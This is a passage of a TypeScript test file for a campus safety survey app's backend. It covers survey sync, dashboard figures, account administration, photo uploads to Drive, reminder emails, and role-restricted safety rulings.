      id: 'g', floorLevel: 'External' as const, type: 'Guardroom' as const, name: 'Guardroom', photos: {}, notes: {},
      scores: { 'Flush Tanks': 'Good' } as SurveyLocation['scores'],
    };
    const item = makeSurvey({ locations: [makeSurvey().survey.locations[0]!, guard] });
    expect(ok(push(t, item)).results[0]!.status).toBe('rejected');
  });

  test('a new survey shows on the dashboard at once, and its Unsafe items with it', () => {
    const admin = login('admin@tcf.test');
    const before = ok(call<{ schools: { surveyId: string }[] }>('dashboard.get', {}, admin)); // now cached
    const t = login('surveyor@tcf.test');
    const item = makeSurvey(); // Roof Screeding Unsafe, with its photo
    ok(push(t, item));
    const after = ok(call<{ schools: { surveyId: string; unsafeItems?: string[] }[] }>('dashboard.get', {}, admin));
    expect(before.schools.some((s) => s.surveyId === item.survey.id)).toBe(false);
    const row = after.schools.find((s) => s.surveyId === item.survey.id);
    expect(row?.unsafeItems).toEqual(['Roof Screeding/roof drainage']);
  });
});

describe('W57 dashboard read', () => {
  test('neighbouring columns come in a few block reads, with exactly the rows one read per column gave', () => {
    const t = login('surveyor@tcf.test');
    ok(push(t, makeSurvey(), makeSurvey()));
    // Someone moved a column far away in the live sheet: it still reads right, in its own block.
    const tab = env.responses.tabs.get(RESPONSES_TAB)!;
    const at = tab[0]!.map(String).indexOf('Submitted By');
    for (const row of tab) row.push(row.splice(at, 1)[0]!);
    const header = env.responses.header(RESPONSES_TAB)!;
    const last = env.responses.lastRow(RESPONSES_TAB);
    const byColumn = DASHBOARD_COLUMNS.map((name) => {
      const i = header.findIndex((h) => h.trim().toLowerCase() === name.toLowerCase());
      return { name, values: i < 0 ? [] : env.responses.readColumn(RESPONSES_TAB, i + 1, 2, last - 1) };
    });
    const expected = Array.from({ length: last - 1 }, (_, r) => Object.fromEntries(byColumn.map((c) => [c.name, c.values[r] ?? ''])));
    const blocks = vi.spyOn(env.responses, 'readBlock');
    const columns = vi.spyOn(env.responses, 'readColumn');
    expect(columnRows(env, RESPONSES_TAB, DASHBOARD_COLUMNS)).toEqual(expected);
    expect(columns).not.toHaveBeenCalled();
    expect(blocks.mock.calls.length).toBeLessThanOrEqual(6);
    expect(blocks.mock.calls.length).toBeGreaterThan(1);
  });
});

describe('W59 Guardroom Distribution Board', () => {
  test('a Guardroom without Distribution Board (phone not yet updated) is accepted; with it, it is written', () => {
    const t = login('surveyor@tcf.test');
    const roof = makeSurvey().survey.locations[0]!;
    const toiletItems = Object.fromEntries(rubricGroupsForLocation('Toilet').map((g) => [g.name, 'Good'])) as SurveyLocation['scores'];
    const guard = (scores: SurveyLocation['scores']) => ({ id: 'g', floorLevel: 'External' as const, type: 'Guardroom' as const, name: 'Guardroom', photos: {}, notes: {}, scores });
    const old = makeSurvey({ locations: [roof, guard(toiletItems)] });
    expect(ok(push(t, old)).results[0]).toMatchObject({ status: 'ok' });
    const now = makeSurvey({ locations: [roof, guard({ ...toiletItems, 'Distribution Board': 'Good' })] });
    expect(ok(push(t, now)).results[0]).toMatchObject({ status: 'ok' });
    expect(rowsFor(now.survey.id).find((r) => r['Location Type'] === 'Guardroom')!['Distribution Board']).toBe('Good');
  });
});

describe('W60 sibling Guardroom / Canteen / UGWT', () => {
  test('the latest of each by name comes with the sibling answer; Unsafe answers are left out; W56 rows count by name', () => {
    const surveyor = login('surveyor@tcf.test');
    const sibling = () => ok(call<SiblingExternalResult>('schools.siblingExternal', { schoolId: '948' }, surveyor));
    expect(sibling().shared).toEqual([]);
    const roof = makeSurvey().survey.locations[0]!;
    const all = (t: SurveyLocation['type']) => Object.fromEntries(rubricGroupsForLocation(t).map((g) => [g.name, 'Good'])) as SurveyLocation['scores'];
    const loc = (type: SurveyLocation['type'], name: string, scores: SurveyLocation['scores'], photos: Loc['photos'] = {}) =>
      ({ id: name, floorLevel: 'External' as const, type, name, scores, photos, notes: {} });
    const photoId = ids();
    const guard = loc('Guardroom', 'Guardroom', { ...all('Guardroom'), 'Ceiling Condition i.e. cracks & seepage': 'Very Poor' }, { 'Ceiling Condition i.e. cracks & seepage': [photoId] });
    const first = makeSurvey({ locations: [roof, guard, loc('Canteen & UGWT', 'UGWT', all('Canteen & UGWT'))] });
    ok(push(surveyor, first));
    const later = makeSurvey({ locations: [roof, loc('Canteen', 'Canteen', { ...all('Canteen'), Paint: 'Poor' })] });
    ok(push(surveyor, later));
    const shared = sibling().shared!;
    const by = (type: string) => shared.find((s) => s.type === type)!;
    expect(shared.map((s) => s.type).sort()).toEqual(['Canteen', 'Guardroom', 'UGWT']);
    expect(by('Guardroom').scores['Ceiling Condition i.e. cracks & seepage']).toBeUndefined();
    expect(by('Guardroom').unsafeThere).toEqual(['Ceiling Condition i.e. cracks & seepage']);
    expect(by('Guardroom').scores['Flush Tanks']).toBe('Good');
    expect(by('Canteen').scores['Paint']).toBe('Poor');
    // The W56 "Canteen & UGWT" row named UGWT arrives as UGWT, with UGWT's items only.
    expect(Object.keys(by('UGWT').scores).sort()).toEqual(rubricGroupsForLocation('UGWT').map((g) => g.name).filter((n) => n !== 'External Plumbing').sort());
    expect(by('Guardroom').campusName).toBe('OGS Trust Campus');
  });
});

describe('W63 campus breakup', () => {
  test('the dashboard carries the breakup from the Campus Survey Plan tab', () => {
    ok(push(login('surveyor@tcf.test'), makeSurvey())); // campus 947, Roof Screeding Unsafe
    const d = ok(call<DashboardData>('dashboard.get', {}, login('reviewer@tcf.test')));
    expect(d.breakup?.total.campuses).toBe(7);
    expect(d.breakup?.withApp).toMatchObject({ campuses: 3, surveyed: 1, surveyedUnsafe: 1, remaining: 2, notInAppList: 1 });
    expect(d.breakup?.doneWithoutApp).toMatchObject({ campuses: 2, safe: 1, unsafe: 1 });
  });
});

describe('W64 R&M Plan 2026-27', () => {
  test('the campus list marks campuses in the R&M Plan 2026-27 tab', () => {
    const list = ok(call<{ schools: School[] }>('schools.list', {}, login('surveyor@tcf.test'))).schools;
    expect(list.find((s) => s.schoolId === '948')?.rmPlanned).toBe(true);
    expect(list.find((s) => s.schoolId === '947')?.rmPlanned).toBeUndefined();
  });
});

describe('W75 admin creates and deletes accounts', () => {
  test('a created account is active with a one-time password that must be changed', () => {
    const admin = login('admin@tcf.test');
    const made = ok(call<{ user: { id: string; status: string; role: string }; temporaryPassword: string }>('admin.users.create', { name: 'New Surveyor', email: 'New.Surveyor@tcf.test', role: 'SURVEYOR' }, admin));
    expect(made.user).toMatchObject({ status: 'ACTIVE', role: 'SURVEYOR' });
    const who = ok(call<{ mustChangePassword: boolean; sessionToken: string }>('auth.login', { email: 'new.surveyor@tcf.test', password: made.temporaryPassword }));
    expect(who.mustChangePassword).toBe(true);
    // The same email can't be created twice; a non-admin can't create or delete.
    expect(code(call('admin.users.create', { name: 'Again', email: 'new.surveyor@tcf.test', role: 'SURVEYOR' }, admin))).toBe('CONFLICT');
    const reviewer = login('reviewer@tcf.test');
    expect(code(call('admin.users.create', { name: 'X Y', email: 'x@tcf.test', role: 'SURVEYOR' }, reviewer))).toBe('FORBIDDEN');
    expect(code(call('admin.users.delete', { userId: made.user.id }, reviewer))).toBe('FORBIDDEN');
  });

  test('deleting removes the account and its sign-in; other users and its surveys stay', () => {
    const admin = login('admin@tcf.test');
    const surveyor = login('surveyor@tcf.test');
    const before = ok(call<{ users: { id: string; email: string }[] }>('admin.users.list', {}, admin)).users;
    const target = before.find((u) => u.email === 'surveyor@tcf.test')!;
    expect(ok(call('admin.users.delete', { userId: target.id }, admin))).toEqual({ ok: true });
    const after = ok(call<{ users: { id: string; email: string }[] }>('admin.users.list', {}, admin)).users;
    expect(after.map((u) => u.email).sort()).toEqual(before.map((u) => u.email).filter((e) => e !== 'surveyor@tcf.test').sort());
    // Their session and password no longer work; the others still do.
    expect(code(call('auth.whoami', {}, surveyor))).toBe('UNAUTHENTICATED');
    expect(code(call('auth.login', { email: 'surveyor@tcf.test', password: DEV_PASSWORD }))).not.toBe('ok');
    expect(code(call('auth.whoami', {}, login('reviewer@tcf.test')))).toBe('ok');
    // The email is free again.
    expect(code(call('admin.users.create', { name: 'Dev Surveyor', email: 'surveyor@tcf.test', role: 'SURVEYOR' }, admin))).toBe('ok');
  });

  test('not yourself, and not the only administrator', () => {
    const admin = login('admin@tcf.test');
    const me = ok(call<{ users: { id: string; email: string }[] }>('admin.users.list', {}, admin)).users.find((u) => u.email === 'admin@tcf.test')!;
    expect(code(call('admin.users.delete', { userId: me.id }, admin))).toBe('VALIDATION');
    expect(code(call('admin.users.delete', { userId: 'nobody' }, admin))).toBe('NOT_FOUND');
  });
});

describe('W107 public Minor defects page', () => {
  function uploadOne(t: string, attachmentId: string, bytes: Uint8Array) {
    return call<UploadResult>('files.upload', { attachmentId, chunkIndex: 0, chunkCount: 1, totalSize: bytes.length, data: base64Encode(bytes) }, t);
  }

  test('works without a session, lists only minor defects, and serves only their photos', () => {
    const t = login('surveyor@tcf.test');
    const minorPhoto = ids();
    const safetyPhoto = ids();
    const item = makeSurvey({
      locations: [
        location(
          'Roof 1',
          'Roof',
          {
            'Access to roof area /tanks': 'Very Poor',
            'Roof Screeding/roof drainage': 'Very Poor',
            'Water Storage (Overhead Tank)': 'Ok',
            'External Plumbing': 'Good',
            'Grill Gate': 'N/A',
            'Solar Panels/Inverter/Batteries': 'Good',
            Plaster: 'Good',
            Masonry: 'Good',
          },
          { 'Access to roof area /tanks': [minorPhoto], 'Roof Screeding/roof drainage': [safetyPhoto] },
        ),
      ],
    });
    ok(push(t, item));
    ok(uploadOne(t, minorPhoto, jpeg(1000, 13)));
    ok(uploadOne(t, safetyPhoto, jpeg(1000, 17)));

    const res = ok(call<{ campuses: { campus: string; defects: { item: string }[]; photos: { id: string }[] }[] }>('public.minorDefects', {}));
    expect(res.campuses).toHaveLength(1);
    expect(res.campuses[0]!.campus).toBe('OGS Trust Campus');
    expect(res.campuses[0]!.defects.map((d) => d.item).join()).toMatch(/Access to roof/);
    expect(res.campuses[0]!.photos.map((p) => p.id)).toEqual([minorPhoto]);
    expect(JSON.stringify(res)).not.toMatch(/APM|ASM|Principal|surveyor@/);

    expect(ok(call<{ data: string }>('public.photo', { attachmentId: minorPhoto })).data).toBe(base64Encode(jpeg(1000, 13)));
    // W109: a thumbnail falls back to the photo when Drive has no preview yet, and is kept for the next visit.
    expect(ok(call<{ data: string }>('public.photo', { attachmentId: minorPhoto, size: 'thumb' })).data).toBe(base64Encode(jpeg(1000, 13)));
    expect(env.cache.get(`pthumb:${minorPhoto}`)).toBeTruthy();
    expect(code(call('public.photo', { attachmentId: minorPhoto, size: 'huge' }))).toBe('VALIDATION');
    // A safety photo, or any id the page doesn't list, is not served without a session.
    expect(code(call('public.photo', { attachmentId: safetyPhoto }))).toBe('NOT_FOUND');
    expect(code(call('public.photo', { attachmentId: 'nope' }))).toBe('NOT_FOUND');
  });
});

describe('W108 photo uploads under load; photos no longer on the phone', () => {
  function uploadOne(t: string, attachmentId: string, bytes: Uint8Array) {
    return call<UploadResult>('files.upload', { attachmentId, chunkIndex: 0, chunkCount: 1, totalSize: bytes.length, data: base64Encode(bytes) }, t);
  }

  test('a one-chunk photo takes the server lock once (the claim), and once more only for a new folder', () => {
    const t = login('surveyor@tcf.test');
    const one = makeSurvey();
    const two = makeSurvey();
    ok(push(t, one, two));
    const spy = vi.spyOn(env.lock, 'tryLock');
    ok(uploadOne(t, one.attachments[0]!.id, jpeg(1000, 7)));
    expect(spy).toHaveBeenCalledTimes(2); // claim + the survey's new folder
    spy.mockClear();
    // Same campus and date, another survey: its own folder is new too; a second photo of a known folder needs only the claim.
    ok(uploadOne(t, two.attachments[0]!.id, jpeg(1000, 9)));
    const firstFolderLocks = spy.mock.calls.length;
    expect(firstFolderLocks).toBeLessThanOrEqual(2);
    expect(Table.of(env, 'FILES', 'attachmentId').lookup(one.attachments[0]!.id)?.state).toBe('done');
    spy.mockRestore();
  });

  test('files.mine lists only my photos still expected; files.notOnPhone marks them; the admin panel counts them apart', () => {
    const t = login('surveyor@tcf.test');
    const item = makeSurvey();
    ok(push(t, item));
    const id = item.attachments[0]!.id;
    expect(ok(call<{ pending: string[] }>('files.mine', {}, t)).pending).toEqual([id]);
    // Another user cannot mark my photo.
    expect(ok(call<{ marked: number }>('files.notOnPhone', { attachmentIds: [id] }, login('admin@tcf.test'))).marked).toBe(0);
    expect(ok(call<{ marked: number }>('files.notOnPhone', { attachmentIds: [id, 'nope'] }, t)).marked).toBe(1);
    expect(ok(call<{ pending: string[] }>('files.mine', {}, t)).pending).toEqual([]);
    expect(ok(call<{ states: Record<string, string> }>('files.status', { attachmentIds: [id] }, t)).states[id]).toBe('missing');

    env.clock.now += 25 * 60 * 60 * 1000; // a day later
    const stalled = ok(call<{ surveys: { surveyId: string; waiting: number; notOnPhone?: number }[] }>('files.stalled', {}, login('admin@tcf.test')));
    expect(stalled.surveys.find((s) => s.surveyId === item.survey.id)).toMatchObject({ waiting: 0, notOnPhone: 1 });

    // If the phone does find it after all, it still uploads.
    ok(uploadOne(t, id, jpeg(1000, 11)));
    expect(Table.of(env, 'FILES', 'attachmentId').lookup(id)?.state).toBe('done');
  });

  test('a received photo is never marked missing', () => {
    const t = login('surveyor@tcf.test');
    const item = makeSurvey();
    ok(push(t, item));
    const id = item.attachments[0]!.id;
    ok(uploadOne(t, id, jpeg(1000, 5)));
    expect(ok(call<{ marked: number }>('files.notOnPhone', { attachmentIds: [id] }, t)).marked).toBe(0);
    expect(Table.of(env, 'FILES', 'attachmentId').lookup(id)?.state).toBe('done');
  });
});

describe('W111 direct upload to Drive, rescue, daily reminder', () => {
  const origin = 'https://tcfmqi.web.app';

  test('directStart opens a link for the App address only; directDone records the photo once, checking its size', () => {
    const t = login('surveyor@tcf.test');
    const item = makeSurvey();
    ok(push(t, item));
    const a = item.attachments[0]!;
    expect(code(call('files.directStart', { attachmentId: a.id, totalSize: a.size, origin: 'https://evil.example' }, t))).toBe('VALIDATION');
    const start = ok(call<{ done: boolean; uploadUrl: string }>('files.directStart', { attachmentId: a.id, totalSize: a.size, origin }, t));
    expect(start.done).toBe(false);
    // A second start while the first is still in flight is told to wait.
    expect(code(call('files.directStart', { attachmentId: a.id, totalSize: a.size, origin }, t))).toBe('LOCK_TIMEOUT');
    // The phone sends the bytes to the link (here: the fake Drive) and reports the file id.
    const wrong = env.drive.putChunk(env.drive.startResumable('x', 'w.jpg', 'image/jpeg', 10), jpeg(10, 3), 0, 10);
    expect(code(call('files.directDone', { attachmentId: a.id, fileId: wrong.fileId }, t))).toBe('INTERNAL'); // wrong size
    const put = env.drive.putChunk(start.uploadUrl, jpeg(a.size, 7), 0, a.size);
    const done = ok(call<{ done: boolean; url: string }>('files.directDone', { attachmentId: a.id, fileId: put.fileId }, t));
    expect(done.done).toBe(true);
    expect(Table.of(env, 'FILES', 'attachmentId').lookup(a.id)?.state).toBe('done');
    expect(attachmentRows(item.survey.id).filter((r) => r['Photo URL'])).toHaveLength(1);
    // Asking again answers from the ledger; no second row.
    ok(call('files.directDone', { attachmentId: a.id, fileId: put.fileId! }, t));
    expect(attachmentRows(item.survey.id).filter((r) => r['Photo URL'])).toHaveLength(1);
    expect(ok(call<{ done: boolean }>('files.directStart', { attachmentId: a.id, totalSize: a.size, origin }, t)).done).toBe(true);
  });

  test('an admin asks for a rescue; sync.pull tells that phone; its answer shows in the admin panel', () => {
    const t = login('surveyor@tcf.test');
    const admin = login('admin@tcf.test');
    const item = makeSurvey();
    ok(push(t, item));
    expect(code(call('files.rescue', { surveyId: item.survey.id }, t))).toBe('FORBIDDEN'); // surveyors can't
    ok(call('files.rescue', { surveyId: item.survey.id }, admin));
    expect(ok(call<{ rescue?: string[] }>('sync.pull', {}, t)).rescue).toEqual([item.survey.id]);
    expect(ok(call<{ rescue?: string[] }>('sync.pull', {}, admin)).rescue).toBeUndefined();
    ok(call('files.rescueDone', { surveyId: item.survey.id, resent: 0, missing: 1 }, t));
    expect(ok(call<{ rescue?: string[] }>('sync.pull', {}, t)).rescue).toBeUndefined();
    env.clock.now += 25 * 60 * 60 * 1000;
    const list = ok(call<{ surveys: { surveyId: string; rescue?: { resent?: number; missing?: number } }[] }>('files.stalled', {}, admin)).surveys;
    expect(list.find((s) => s.surveyId === item.survey.id)?.rescue).toMatchObject({ resent: 0, missing: 1 });
  });

  test('the daily reminder emails each surveyor with photos waiting over a day, and the admin a summary', () => {
    const t = login('surveyor@tcf.test');
    const item = makeSurvey();
    ok(push(t, item));
    env.props.set('ADMIN_EMAIL', 'admin@tcf.test');
    expect(sendPhotoReminders(new Ctx(env, 'r1', 'reminder'))).toEqual({ surveyors: 0, admin: false }); // not a day yet
    env.clock.now += 25 * 60 * 60 * 1000;
    expect(sendPhotoReminders(new Ctx(env, 'r2', 'reminder'))).toEqual({ surveyors: 1, admin: true });
    const [toSurveyor, toAdmin] = env.mail.sent;
    expect(toSurveyor!.to).toBe('surveyor@tcf.test');
    expect(toSurveyor!.subject).toBe('MQI: 1 photo is still on your phone');
    expect(toSurveyor!.body).toContain('OGS Trust Campus: 1 of 1 photos');
    expect(toSurveyor!.body).toContain('Send photos now');
    expect(toAdmin!.to).toBe('admin@tcf.test');
  });
});

describe('W123 HOCO rulings on Unsafe status', () => {
  const rule = (session: string, campusId: string, status: string, remark = 'Checked on site by HOCO') => call('safety.rule', { campusId, status, remark }, session);

  test('a Verifier rules a surveyed campus Safe: it counts Safe, the observation stays on record, withdrawing restores it', () => {
    ok(push(login('surveyor@tcf.test'), makeSurvey())); // campus 947, Roof Screeding Unsafe (Partially Unsafe)
    const v = login('verifier@tcf.test');
    expect(code(rule(v, '947', 'safe'))).toBe('ok');
    let d = ok(call<DashboardData>('dashboard.get', {}, v));
    const s = d.schools.find((x) => x.schoolId === '947')!;
    expect(s.unsafeItems).toEqual(['Roof Screeding/roof drainage']);
    expect(s.ruling).toMatchObject({ status: 'safe', observed: 'partial', remark: 'Checked on site by HOCO', by: 'Dev Verifier' });
    expect(d.breakup?.withApp).toMatchObject({ surveyed: 1, surveyedUnsafe: 0, surveyedSafe: 1 });
    expect(code(rule(v, '947', 'withdraw', ''))).toBe('ok');
    d = ok(call<DashboardData>('dashboard.get', {}, v));
    expect(d.schools.find((x) => x.schoolId === '947')!.ruling).toBeUndefined();
    expect(d.breakup?.withApp).toMatchObject({ surveyedUnsafe: 1, surveyedSafe: 0 });
    // The log keeps every decision.
    expect(env.responses.lastRow('HOCO Safety Rulings')).toBe(3);
  });

  test('a campus not surveyed is marked Critically Unsafe directly; it stays pending survey in the totals', () => {
    const v = login('verifier@tcf.test');
    ok(rule(v, '948', 'critical'));
    const d = ok(call<DashboardData>('dashboard.get', {}, v));
    expect(d.rulings?.['948']).toMatchObject({ status: 'critical', observed: 'none', name: 'OGS Trust Campus II' });
    expect(d.breakup?.withApp).toMatchObject({ surveyed: 0, remaining: 3, hocoUnsafeNotSurveyed: 1 });
  });

  test('a Done without App campus follows the ruling', () => {
    const v = login('verifier@tcf.test');
    const d0 = ok(call<DashboardData>('dashboard.get', {}, v));
    const unsafe = d0.doneWithoutAppCampuses?.find((c) => c.assessment === 'Unsafe');
    expect(unsafe).toBeDefined();
    expect(unsafe!.campusId).not.toBe('');
    ok(rule(v, unsafe!.campusId, 'safe'));
    const d = ok(call<DashboardData>('dashboard.get', {}, v));
    expect(d.breakup?.doneWithoutApp).toMatchObject({ safe: 2, unsafe: 0 });
    expect(d.rulings?.[unsafe!.campusId]?.observed).toBe('unsafe');
  });

  test('only Verifiers and Admins may rule; a remark is required; the campus must be in the list', () => {
    expect(code(rule(login('surveyor@tcf.test'), '947', 'safe'))).toBe('FORBIDDEN');
    expect(code(rule(login('reviewer@tcf.test'), '947', 'safe'))).toBe('FORBIDDEN');
    expect(code(rule(login('costs@tcf.test'), '947', 'safe'))).toBe('FORBIDDEN');
    const admin = login('admin@tcf.test');
    expect(code(rule(admin, '947', 'safe', ''))).toBe('VALIDATION');
    expect(code(rule(admin, 'no-such-campus', 'safe'))).toBe('VALIDATION');
    expect(code(rule(admin, '947', 'partial'))).toBe('ok');
  });
});

describe('W125 HOCO assigns a Structural Consultant', () => {
  const assign = (session: string, campusId: string, consultant: string, contact = '') => call('safety.assign', { campusId, consultant, contact }, session);

  test('a new consultant is added to the list on the spot, reused by name, recorded on the ruling, and can be removed', () => {
    const v = login('verifier@tcf.test');
    const r1 = ok(assign(v, '947', '  Engr.  Asif Structures ', '0300-0000000')) as { assignment: { consultant: string }; consultants: { name: string }[] };
    expect(r1.assignment.consultant).toBe('Engr. Asif Structures');
    expect(r1.consultants.map((c) => c.name)).toEqual(['Engr. Asif Structures']);
    // The same name in other case is the same consultant: not added twice.
    const r2 = ok(assign(v, '948', 'engr. asif structures')) as { assignment: { consultant: string }; consultants: unknown[] };
    expect(r2.assignment.consultant).toBe('Engr. Asif Structures');
    expect(r2.consultants).toHaveLength(1);
    expect(env.responses.lastRow('Structural Consultants')).toBe(2);
    let d = ok(call<DashboardData>('dashboard.get', {}, v));
    expect(d.consultants).toEqual([{ name: 'Engr. Asif Structures', contact: '0300-0000000' }]);
    expect(d.assignments?.['947']).toMatchObject({ consultant: 'Engr. Asif Structures', by: 'Dev Verifier' });
    ok(call('safety.rule', { campusId: '947', status: 'partial', remark: 'Consultant confirmed on site' }, v));
    d = ok(call<DashboardData>('dashboard.get', {}, v));
    expect(d.rulings?.['947']?.consultant).toBe('Engr. Asif Structures');
    ok(assign(v, '947', ''));
    d = ok(call<DashboardData>('dashboard.get', {}, v));
    expect(d.assignments?.['947']).toBeUndefined();
    expect(d.assignments?.['948']).toBeDefined();
  });

  test('only Verifiers and Admins may assign; the name must be real; the campus must be in the list', () => {
    expect(code(assign(login('surveyor@tcf.test'), '947', 'Someone Consulting'))).toBe('FORBIDDEN');
    expect(code(assign(login('reviewer@tcf.test'), '947', 'Someone Consulting'))).toBe('FORBIDDEN');
    const admin = login('admin@tcf.test');
    expect(code(assign(admin, '947', 'ab'))).toBe('VALIDATION');
    expect(code(assign(admin, 'no-such-campus', 'Someone Consulting'))).toBe('VALIDATION');
    expect(code(assign(admin, '947', 'Someone Consulting'))).toBe('ok');
  });
});

describe('W127 a new log tab gets each column once', () => {
  test('the first ruling creates the rulings tab with a single header', () => {
    ok(call('safety.rule', { campusId: '947', status: 'safe', remark: 'Checked on site by HOCO' }, login('verifier@tcf.test')));
    const header = env.responses.header('HOCO Safety Rulings')!;
    expect(new Set(header).size).toBe(header.length);
  });
});
